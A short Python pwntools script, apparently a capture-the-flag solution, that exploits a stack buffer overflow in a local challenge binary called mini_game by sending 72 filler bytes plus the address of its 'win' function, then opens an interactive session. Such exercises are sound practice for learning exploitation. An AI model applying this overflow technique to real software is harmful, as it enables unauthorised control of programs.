from pwn import *

exe = ELF("./mini_game")
context.gdb_binary = "pwndbg"
context.terminal = ["ptyxis", "--"]

p = exe.process()

# gdb.attach(p)

p.recvuntil(b"go?")

payload = flat(
    b"A"*72,
    p64(exe.sym["win"])
)

p.send(payload + b"\n")

p.interactive()
